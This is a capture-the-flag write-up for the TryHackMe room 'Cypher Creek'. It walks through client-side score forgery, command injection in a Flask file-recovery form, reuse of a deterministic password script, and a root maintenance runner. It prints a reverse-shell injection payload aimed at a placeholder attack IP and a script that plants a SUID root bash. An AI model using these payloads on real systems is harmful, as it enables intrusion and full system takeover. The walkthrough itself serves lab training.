# TryHackMe: Cypher Creek — Writeup
* **Difficulty:** Easy
* **Category:** Boot to Root / Side Quest

---

## 🎯 Executive Summary
Cypher Creek is a boot-to-root room that highlights the severe risks of client-side validation, raw command concatenation, deterministic password generation, and insecure file execution permissions in background daemons.

---

## 🗺️ Attack Chain Overview
1. **Bypassing Game Logic:** Manipulating client-side HMAC signature checks to unlock the file recovery portal.
2. **Command Injection (RCE):** Escaping a shell command wrapper to drop an interactive reverse shell as the `relay` user.
3. **Horizontal Privilege Escalation:** Replicating a deterministic key-generation routine to switch to the `operator` account.
4. **Vertical Privilege Escalation:** Exploiting a root-level task runner to gain full system `root` access.

---

## 💻 Step-by-Step Walkthrough

### 🏠 Step 1: Client-Side Scoreboard Forgery (Flag 1)
Our initial port scan revealed a Python/Werkzeug application running on port **31337**. Navigating to the page presented an "unwinnable" Yeti clicking game.

Inspecting `static/game.js` revealed that score submission relies on an HMAC-SHA256 signature generated locally with a static secret:

```javascript
const SCORE_SECRET = "yeti-loves-round-numbers";
const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
```

Because validation happens entirely on the client before shipping to `/api/score`, we can bypass the game entirely. By opening the browser console (`F12`) and executing the submission routine manually, we successfully unlock the vault:

```javascript
submitScore(100);
```
* **Flag 1 (Claim the prize the game always promised):** `THM{...}`

---

### 🪟 Step 2: Command Injection to Reverse Shell (Flag 2)
Upon entering the vault, we are presented with a file recovery input mechanism. Inspecting the backend code (`app.py`), we find a classic remote code execution vulnerability where user input is concatenated straight into a shell command:

```python
cmd = "/opt/cypher-stream/recover.sh " + household
out = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT)
```

Because the script throws a Python exception if the household name doesn't exist, we use a semicolon operator paired with an execution safety handler (`; <command> ; true`) to split the command boundary. 

By passing an interactive shell string directly into the web form input field, we force the server to connect back to our attack machine:

```text
Household input: Hashley; bash -c 'bash -i >& /dev/tcp/<YOUR_ATTACK_IP>/4444 0>&1'; true
```
* **Flag 2 (Your first foothold on the machine):** `THM{...}`

---

### 👤 Step 3: Pivoting to the Operator Account (Flags 3 & 4)
Enumerating `/opt/cypher-stream/`, we find an internal documentation flag file along with a deterministic password rotation script named `keygen.py`:

```python
ROTATION_SALT = "ransommit-cypher-2026"
def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]
```
* **Flag 3 (The relay left notes to itself):** `THM{...}`

Because the password for the local `operator` account is calculated using a static salt mixed with the current machine's hostname, we run the script locally to print out the plaintext password:

```bash
python3 /opt/cypher-stream/keygen.py
```

Spawning a stable terminal wrapper using Python PTY, we use the generated 16-character hexadecimal string to switch user accounts:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
su operator
```

Checking the user's home folder reveals the next objective file:
* **Flag 4 (The same recipe, every time):** `THM{...}`

---

### 👑 Step 4: Root Privilege Escalation (Flag 5)
Further enumeration of the running scripts reveals a background task script running as root (`relay-maintenance-runner.py`). It monitors the `/home/operator/maintenance/` directory every 3 seconds, executing any script dropped inside it using bash before immediately deleting it:

```python
subprocess.run(["/bin/bash", path], timeout=10)
os.remove(path)
```

Since our `operator` account owns this folder, we can drop a malicious bash script (`pwn.sh`) inside it to copy a bash binary into `/tmp` and attach SUID execution flags:

```bash
echo '#!/bin/bash' > /home/operator/maintenance/pwn.sh
echo 'cp /bin/bash /tmp/rootbash' >> /home/operator/maintenance/pwn.sh
echo 'chmod +xs /tmp/rootbash' >> /home/operator/maintenance/pwn.sh
chmod +x /home/operator/maintenance/pwn.sh
```

After a few seconds, the daemon processes and clears our file. We execute our compiled SUID binary with the persistence flag (`-p`) to immediately drop into a root prompt:

```bash
/tmp/rootbash -p
```

Navigating to the `/root` directory completes the machine!
* **Flag 5 (Who really runs the relay):** `THM{...}`
